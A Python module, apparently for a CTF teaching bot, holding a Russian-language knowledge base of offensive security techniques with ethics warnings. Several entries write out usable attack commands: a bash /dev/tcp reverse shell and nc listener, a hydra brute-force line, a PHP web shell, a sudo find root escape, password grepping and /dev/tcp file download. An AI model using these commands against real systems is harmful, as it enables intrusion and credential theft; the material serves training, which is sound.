"""
База знаний техник (Knowledge Base).

Краткие объяснения распространённых приёмов, сгруппированные по темам.
Бот показывает их ученику, когда тот выбирает «изучить технику».
Цель — не дать готовое решение, а объяснить механику, чтобы ученик
САМ понял, как и почему это работает.
"""

from dataclasses import dataclass


@dataclass
class Technique:
    key: str
    title: str
    category: str
    what: str        # что это
    why_works: str   # почему работает
    how: str         # как выглядит (общо, без готового эксплойта)
    warning: str     # на что обратить внимание / этика


TECHNIQUES: list[Technique] = [
    # ----------------------------------------------------------------- WEB -- #
    Technique(
        key="sqli",
        title="SQL-инъекция (SQLi)",
        category="Web",
        what="Внедрение SQL-кода в параметр, который приложение подставляет "
             "в SQL-запрос без должной фильтрации.",
        why_works="Если ввод пользователя конкатенируется в строку запроса "
                  "(напр. \"SELECT * FROM users WHERE id=\" + input), то "
                  "специальные символы (' -- UNION) меняют логику запроса.",
        how="Проверка: добавить ' в параметр (?id=1'). Если ответ меняется/ "
            "падает — признак SQLi. Дальше: UNION-атаки для извлечения данных, "
            "или sqlmap для автоматизации (но сначала пойми руками).",
        warning="Делай ТОЛЬКО на авторизованных стендах. SQLi на чужом сайте "
                "— уголовное преступление.",
    ),
    Technique(
        key="lfi",
        title="LFI / Path Traversal (чтение файлов)",
        category="Web",
        what="Чтение произвольных файлов сервера через параметр, который "
             "принимает путь к файлу (напр. ?page=about.php).",
        why_works="Сервер делает include/читает файл по пути из ввода без "
                  "проверки. '../../../../etc/passwd' поднимается по дереву "
                  "каталогов.",
        how="Подставь ../../../etc/passwd (Linux) или ..\\..\\windows\\win.ini "
            "(Windows). Если читается — LFI подтверждён. Дальше можно искать "
            "логи/конфиги с паролями или превратить LFI в RCE (log poisoning).",
        warning="Только на авторизованных целях.",
    ),
    Technique(
        key="rce_web",
        title="Удалённое выполнение команд (RCE) через веб",
        category="Web",
        what="Выполнение системных команд на сервере через уязвимое приложение "
             "(форма загрузки, небезопасный eval, десериализация).",
        why_works="Приложение передаёт ввод в системную оболочку (shell_exec, "
                  "os.system) или выполняет загруженный файл как код.",
        how="Если есть форма загрузки — залей web-shell (PHP: system($_GET)). "
            "Если параметр выполняется — вставь reverse-shell payload. "
            "Сначала подними listener: nc -lvnp 4444.",
        warning="RCE = полный контроль. Только на своих/авторизованных стендах.",
    ),
    Technique(
        key="bruteforce_web",
        title="Брутфорс веб-логина (hydra / ffuf)",
        category="Web",
        what="Перебор паролей к форме входа по словарю.",
        why_works="Если нет rate-limit / блокировки аккаунта, сервер отвечает "
                  "по-разному на верный и неверный пароль.",
        how="hydra -l admin -P rockyou.txt <IP> http-post-form "
            "'/login:user=^USER^&pass=^PASS^:F=invalid'. Важно: определи "
            "строку-маркер НЕВЕРНОГО входа (F=).",
        warning="На реальных целях брутфорс шумный и быстро детектится. "
                "В CTF — нормально.",
    ),

    # --------------------------------------------------------------- ENUM -- #
    Technique(
        key="smb_enum",
        title="Перечисление SMB (smbclient / enum4linux)",
        category="Enumeration",
        what="Поиск общих папок, пользователей и прав на Windows/Samba-сервере.",
        why_works="SMB часто разрешает анонимный (guest) доступ или слабые "
                  "права на шару. Это открывает файлы с паролями или путь "
                  "к записи web-root.",
        how="smbclient -L \\\\<IP>\\\\ -N (список шар). enum4linux <IP> — всё "
            "сразу. Если шара доступна на запись и совпадает с web-root — "
            "заливай туда web-shell.",
        warning="—",
    ),
    Technique(
        key="ftp_anon",
        title="Анонимный FTP",
        category="Enumeration",
        what="Доступ к FTP-серверу без пароля (login: anonymous).",
        why_works="Многие FTP-серверы оставляют anonymous-вход включённым "
                  "для «удобства». Там могут лежать бэкапы, конфиги, ключи.",
        how="ftp <IP>, логин anonymous, пароль пустой. Смотри, что внутри. "
            "Обрати внимание на файлы вроде .backup, config, id_rsa.",
        warning="—",
    ),

    # ------------------------------------------------------------ PRIVESC -- #
    Technique(
        key="suid",
        title="SUID-бинарники и GTFOBins",
        category="Privilege Escalation",
        what="Бинарники с установленным SUID-битом выполняются от имени "
             "ВЛАДЕЛЬЦА файла (часто root), а не запустившего пользователя.",
        why_works="Если у root-ового бинарника есть SUID и он умеет выполнять "
                  "команды/читать файлы (find, vim, python, perl, nmap), то "
                  "обычный пользователь через него получает root-возможности.",
        how="find / -perm -4000 2>/dev/null — найдёт все SUID-бинарники. "
            "Каждый нестандартный проверь на gtfobins.github.io — там "
            "готовые команды для получения shell.",
        warning="Не трогай SUID на боевых системах без разрешения.",
    ),
    Technique(
        key="sudo_l",
        title="sudo -l и эксплуатация sudo-прав",
        category="Privilege Escalation",
        what="Команда sudo -l показывает, что текущему пользователю разрешено "
             "запускать от имени root (или других пользователей).",
        why_works="Если разрешено (ALL) NOPASSWD для бинарника, который может "
                  "выполнять команды — это прямой мост к root без пароля.",
        how="sudo -l. Видишь '/usr/bin/find'? Иди на GTFOBins -> find -> sudo. "
            "Получишь готовую команду вида sudo find . -exec /bin/sh \\; -quit.",
        warning="—",
    ),
    Technique(
        key="cron",
        title="Cron-задачи от root",
        category="Privilege Escalation",
        what="Запланированные задачи, которые cron выполняет от root по "
             "расписанию.",
        why_works="Если cron запускает скрипт от root, а ты можешь этот "
                  "скрипт РЕДАКТИРОВАТЬ (или каталог в его PATH), ты можешь "
                  "вставить туда reverse shell.",
        how="cat /etc/crontab; ls -la /etc/cron*; pspy (без root). Найди "
            "скрипт с правами на запись от твоего пользователя. Допиши "
            "bash-reverse-shell и жди подключения.",
        warning="—",
    ),
    Technique(
        key="kernel",
        title="Kernel exploit (последнее средство)",
        category="Privilege Escalation",
        what="Эксплуатация уязвимости в ядре ОС для повышения до root.",
        why_works="Ядро работает в ring 0. Уязвимость (Dirty COW, Dirty Pipe, "
                  "PwnKit) позволяет обычному процессу выполнить код с "
                  "привилегиями ядра.",
        how="uname -a -> searchsploit по версии ядра. НО: kernel exploit "
            "может уронить машину (kernel panic). Используй ТОЛЬКО когда "
            "других путей нет, и только на CTF-машинах.",
        warning="Высокий риск краха системы. На реальных пентестах kernel "
                "exploits обычно НЕ используют без согласия заказчика.",
    ),
    Technique(
        key="creds_files",
        title="Пароли в конфигах и истории",
        category="Privilege Escalation",
        what="Поиск оставленных учётных данных в конфигах, скриптах, истории "
             "команд, базах данных.",
        why_works="Администраторы часто хардкодят пароли в скриптах/конфигах "
                  "(config.php, wp-config.php, .bash_history). Один пароль "
                  "может подойти к root или sudo.",
        how="grep -ri 'password' / 2>/dev/null; cat ~/.bash_history; "
            "find / -name '*.config' 2>/dev/null. Найденный пароль попробуй: "
            "su root, sudo, SSH, БД.",
        warning="—",
    ),

    # ------------------------------------------------------------- SHELLS -- #
    Technique(
        key="rev_shell",
        title="Reverse shell и его стабилизация",
        category="Shells",
        what="Соединение, которое жертва инициирует САМА к твоей машине "
             "(в отличие от bind shell, где ты подключаешься к жертве).",
        why_works="Обходят большинство файрволов: исходящий трафик разрешён "
                  "чаще, чем входящий. Жертва стучится к твоему listener.",
        how="1) У себя: nc -lvnp 4444. 2) На жертве payload (bash -i >& "
            "/dev/tcp/IP/4444 0>&1). 3) Стабилизация: python3 -c "
            "'import pty;pty.spawn(\"/bin/bash\")', export TERM=xterm, "
            "Ctrl+Z, stty raw -echo; fg.",
        warning="—",
    ),
    Technique(
        key="file_transfer",
        title="Передача файлов на машину-жертву",
        category="Shells",
        what="Как закинуть linpeas, эксплойт или скрипт на скомпрометированный "
             "хост.",
        why_works="После получения shell нужно доставить инструменты. "
                  "Выбор зависит от того, что доступно на жертве.",
        how="Python3: python3 -m http.server 8000 (у себя) + wget/curl (жертва). "
            "Или: на жертве bash -c 'cat < /dev/tcp/IP/8000 > file' с nc "
            "отправителем. SCP, если есть SSH-ключ.",
        warning="—",
    ),
]


def get_technique(key: str) -> Technique | None:
    for t in TECHNIQUES:
        if t.key == key:
            return t
    return None


def techniques_by_category() -> dict[str, list[Technique]]:
    """Сгруппировать техники по категориям для меню."""
    out: dict[str, list[Technique]] = {}
    for t in TECHNIQUES:
        out.setdefault(t.category, []).append(t)
    return out
